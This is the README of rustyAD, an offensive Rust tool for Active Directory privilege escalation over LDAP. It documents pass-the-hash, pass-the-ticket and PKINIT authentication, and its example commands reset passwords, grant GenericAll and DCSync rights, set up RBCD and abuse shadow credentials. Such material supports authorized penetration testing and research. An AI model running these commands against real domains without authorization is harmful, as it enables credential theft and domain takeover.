# rustyAD

**AD Privesc Swiss Army Knife — a Rust rewrite of [bloodyAD](https://github.com/CravateRouge/bloodyAD).**

rustyAD talks to Active Directory over LDAP/LDAPS to read and modify directory
objects for privilege-escalation workflows: reading what you can write, resetting
passwords, editing group membership, manipulating security descriptors (DCSync,
GenericAll, RBCD), creating computers/users, and moving objects.

It ships as a **single static binary** with no Python, no system Kerberos/GSSAPI
libraries, and no external LDAP stack — the LDAP, BER, NTLM, Kerberos and security
descriptor layers are all implemented from scratch in Rust.

> **Authorized use only.** This is an offensive security tool for penetration
> tests, red-team engagements, CTFs and lab research where you have explicit
> permission. Do not use it against systems you are not authorized to test.

---

## Features

- **Single ~3 MB static binary.** Cross-compiles for Linux/Windows/macOS.
- **Custom raw LDAP client** (BER encoder/decoder) — no `ldap3` dependency.
- **Authentication**
  - NTLM bind with **SASL sealing** (channel encryption)
  - **Pass-the-hash** (`LMHASH:NTHASH`)
  - **Kerberos** (password) with GSSAPI sealing — both **RC4-HMAC (RFC 4757)**
    and **AES (RFC 4121 CFX)**, chosen automatically from the KDC's session key
  - **Pass-the-ticket** from an MIT ccache
  - **Certificate / PKINIT** auth from PFX or PEM files (`-c key:cert` or `-c :file.pfx`)
  - **LDAPS / StartTLS**, simple bind
- **Security descriptor engine** — binary SD parse/serialize, ACE manipulation
  for DCSync, GenericAll, RBCD and ownership changes.
- **Clean output** — results on stdout, logs on stderr, optional `--json`.

---

## Install

Requires a recent Rust toolchain (`edition = "2024"`).

```bash
git clone https://github.com/tr3m0x/rustyAD.git
cd rustyAD
cargo build --release
# binary at ./target/release/rustyad
```

Optional shell alias:

```bash
echo 'alias rustyad="$(pwd)/target/release/rustyad"' >> ~/.zshrc
```

---

## Authentication

| Flag | Meaning |
|---|---|
| `-u, --username` | Username |
| `-p, --password` | Password, **or** `LMHASH:NTHASH` for pass-the-hash |
| `-d, --domain` | Domain (NetBIOS or FQDN) |
| `-k, --kerberos` | Use Kerberos. `-k` alone = password→TGT; `-k=ccache=/path` = pass-the-ticket |
| `-c, --certificate` | PKINIT auth. `:file.pfx` for PFX, `key.pem:cert.pem` for PEM files. Username auto-extracted from CN |
| `-H, --host` | DC hostname (used as the SPN target for Kerberos) |
| `-i, --dc-ip` | DC IP (when `--host` can't resolve) |
| `-s, --secure` | `-s` LDAPS · `-ss` simple bind · `-sss` no signing |
| `--gc` | Connect to the Global Catalog (port 3268) |
| `-v, --verbose` | `QUIET` / `INFO` / `DEBUG` / `TRACE` (default `INFO`) |
| `--json` | JSON output for `get` commands |

NTLM with sealing is the default, so password resets and other writes work over
plain LDAP (389) without needing LDAPS.

---

## Commands

### get

| Command | Description |
|---|---|
| `get object <target> [--attr a,b]` | Read attributes of an object |
| `get children <target> [--otype]` | List child objects |
| `get search --filter <ldap> [...]` | Raw LDAP search |
| `get membership <target>` | Groups a target belongs to (recursive) |
| `get dns-dump` | Dump readable DNS records |
| `get writable [--detail]` | Objects/attributes the client can write |

### set

| Command | Description |
|---|---|
| `set object <target> <attr> -v <val>` | Add/replace an attribute (omit `-v` to clear) |
| `set owner <target> <owner>` | Change object ownership |
| `set password <target> <newpass>` | Reset a user/computer password |

### add

| Command | Description |
|---|---|
| `add computer <name> <pass>` | Create a computer account |
| `add user <name> <pass>` | Create a user account |
| `add group-member <group> <member>` | Add a member to a group |
| `add generic-all <target> <trustee>` | Grant full control (ACE) |
| `add dcsync <trustee>` | Grant DCSync on the domain |
| `add rbcd <target> <service>` | Configure resource-based constrained delegation |
| `add uac <target> -f <FLAG>` | Set userAccountControl flags |

### remove

Mirrors `add`: `remove object`, `remove group-member`, `remove generic-all`,
`remove dcsync`, `remove rbcd`, `remove uac`.

### move

| Command | Description |
|---|---|
| `move object <target> <new-parent>` | Move an object to another container/OU |

---

## Examples

In the examples below, substitute your own authorized targets and credentials
for the `<...>` placeholders.

```bash
# Read your own effective write permissions across the domain
rustyad -d <domain> -u <user> -p '<password>' \
        -H <dc-host> -i <dc-ip> get writable --detail

# Reset a password (over NTLM-sealed LDAP)
rustyad -d <domain> -u <user> -p '<password>' \
        -H <dc-host> -i <dc-ip> set password <target> '<new-password>'

# Same, authenticated with Kerberos
rustyad -d <domain> -u <user> -p '<password>' \
        -H <dc-host> -i <dc-ip> -k set password <target> '<new-password>'

# Pass-the-ticket from a ccache
rustyad -d <domain> -u <user> -H <dc-host> -i <dc-ip> \
        -k=ccache=/path/to/ticket.ccache get object <user>

# Pass-the-hash
rustyad -d <domain> -u <user> -p ':<nthash>' \
        -H <dc-host> -i <dc-ip> get object <user>

# Certificate / PKINIT auth (PFX — username extracted from CN)
rustyad -d <domain> -H <dc-host> -i <dc-ip> \
        -c :shadow_cred.pfx get writable

# Certificate / PKINIT auth (separate PEM files)
rustyad -d <domain> -H <dc-host> -i <dc-ip> \
        -c privkey.pem:cert.pem get object <user>

# Shadow credentials: write KeyCredentialLink + PKINIT + UnPAC-the-hash → NT hash
rustyad -d <domain> -u <user> -p '<password>' \
        -H <dc-host> -i <dc-ip> add shadow-credentials <target>

# Create a computer (requires ms-DS-MachineAccountQuota > 0)
rustyad -d <domain> -u <user> -p '<password>' \
        -H <dc-host> -i <dc-ip> add computer <name> '<computer-password>'

# Grant GenericAll, then DCSync
rustyad ... add generic-all 'CN=<target>,...' <attacker>
rustyad ... add dcsync <attacker>
```

---

## Implementation notes

- **NTLM sealing** uses the negotiated 128-bit RC4 session key; all post-bind
  messages are encrypted, so `unicodePwd` writes succeed on port 389.
- **Kerberos GSSAPI** seals per-message tokens with whichever session key the KDC
  returns. Microsoft's LDAP SASL layer uses **RC4-HMAC** sealing (RFC 1964/4757)
  when an RC4 session key is available, and **AES CFX** (RFC 4121, `EC=0`, rotate
  by `RRC`) when RC4 is disabled on the DC — rustyAD handles both automatically.
- **`unicodePwd`** is always sent as the quoted UTF-16LE byte form AD expects.
- **Security descriptors** are parsed and rebuilt at the byte level (owner, DACL,
  ACEs, mixed-endian GUIDs), wire-compatible with bloodyAD/impacket.

---

## Not yet implemented

- `add`/`remove dns-record` (needs binary MS-DNSP record building)

---

## Credits

Protocol behavior and command semantics follow
[bloodyAD](https://github.com/CravateRouge/bloodyAD) by @CravateRouge and its
`badldap` / `badauth` / `kerbad` libraries, which were used as the reference for
the LDAP, NTLM and Kerberos layers.

## License

MIT
